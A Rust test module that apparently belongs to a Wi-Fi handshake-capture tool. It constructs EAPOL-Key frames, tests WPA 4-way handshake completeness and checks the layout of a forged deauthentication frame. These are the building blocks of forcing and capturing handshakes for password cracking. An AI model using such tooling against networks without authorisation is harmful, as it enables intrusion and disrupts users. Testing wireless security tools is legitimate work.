#[cfg(test)]
mod tests {
    use super::*;

    fn make_eapol_frame(
        bssid: [u8; 6],
        client: [u8; 6],
        from_ap: bool,
        message: u8,
        replay: u64,
    ) -> Vec<u8> {
        // Minimal Radiotap header
        let mut pkt = vec![0u8, 0, 8, 0, 0, 0, 0, 0];
        // Data frame header (24 bytes)
        pkt.push(0x08); // data
        pkt.push(if from_ap { 0x02 } else { 0x01 }); // FromDS or ToDS
        pkt.extend_from_slice(&[0, 0]); // duration
        if from_ap {
            pkt.extend_from_slice(&client); // addr1 = DA
            pkt.extend_from_slice(&bssid); // addr2 = BSSID
        } else {
            pkt.extend_from_slice(&bssid); // addr1 = BSSID
            pkt.extend_from_slice(&client); // addr2 = SA
        }
        pkt.extend_from_slice(&[0u8; 6]); // addr3
        pkt.extend_from_slice(&[0, 0]); // seq

        // LLC/SNAP + EAPOL
        pkt.extend_from_slice(&[0xAA, 0xAA, 0x03, 0, 0, 0, 0x88, 0x8E]);
        // EAPOL header: version 2, type 3 (Key), length
        pkt.extend_from_slice(&[2, 3, 0, 121]);
        // EAPOL-Key body (95 fixed bytes)
        let body_start = pkt.len();
        pkt.push(2); // descriptor type RSN
        let key_info: u16 = match message {
            1 => 0x008a, // pairwise + ACK
            2 => 0x010a, // pairwise + MIC
            3 => 0x13ca, // pairwise + Install + ACK + MIC + Secure + Encrypted
            4 => 0x030a, // pairwise + MIC + Secure
            _ => 0,
        };
        pkt.extend_from_slice(&key_info.to_be_bytes());
        pkt.extend_from_slice(&[0x00, 0x10]); // key length
        pkt.extend_from_slice(&replay.to_be_bytes());
        pkt.extend_from_slice(&[0u8; 32]); // nonce
        pkt.extend_from_slice(&[0u8; 16]); // IV
        pkt.extend_from_slice(&[0u8; 8]); // RSC
        pkt.extend_from_slice(&[0u8; 8]); // key ID
        pkt.extend_from_slice(&[0u8; 16]); // MIC
        pkt.extend_from_slice(&[0x00, 0x00]); // key data len
        assert_eq!(pkt.len() - body_start, 95);
        pkt
    }

    #[test]
    fn parses_eapol_message_numbers() {
        let bssid = [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF];
        let client = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];

        for msg in 1..=4u8 {
            let pkt = make_eapol_frame(bssid, client, msg == 1 || msg == 3, msg, 42);
            let parsed = parse_eapol_key_frame(&pkt).expect("valid EAPOL-Key frame");
            assert_eq!(parsed.message, msg);
            assert_eq!(parsed.bssid, bssid);
            assert_eq!(parsed.client, client);
            assert_eq!(parsed.replay_counter, 42);
        }
    }

    #[test]
    fn handshake_requires_valid_pairing() {
        let mut state = HandshakeState::default();
        state.m1_replay = Some(10);
        assert!(!state.is_complete());
        state.m2_replay = Some(11);
        assert!(!state.is_complete()); // mismatched replay
        state.m2_replay = Some(10);
        assert!(state.is_complete());

        let mut m2m3 = HandshakeState::default();
        m2m3.m2_replay = Some(20);
        m2m3.m3_replay = Some(21);
        assert!(m2m3.is_complete());

        let mut m3m4 = HandshakeState::default();
        m3m4.m3_replay = Some(30);
        m3m4.m4_replay = Some(31);
        assert!(!m3m4.is_complete()); // M3+M4 lacks SNonce
    }

    #[test]
    fn deauth_frame_layout_is_valid() {
        let bssid = [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF];
        let client = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let frame = build_deauth_frame(&client, &bssid, 7, 0x123);
        assert_eq!(frame.len(), 8 + 26);
        assert_eq!(&frame[8..10], &[0xC0, 0x00]);
        assert_eq!(&frame[12..18], &client);
        assert_eq!(&frame[18..24], &bssid);
        assert_eq!(&frame[24..30], &bssid);
        assert_eq!(&frame[32..34], &7u16.to_le_bytes());
    }

    #[test]
    fn non_eapol_packet_ignored() {
        let mut pkt = vec![0u8, 0, 8, 0, 0, 0, 0, 0];
        pkt.extend_from_slice(&[0x08, 0x01]);
        pkt.extend_from_slice(&[0u8; 40]);
        assert!(parse_eapol_key_frame(&pkt).is_none());
    }
}
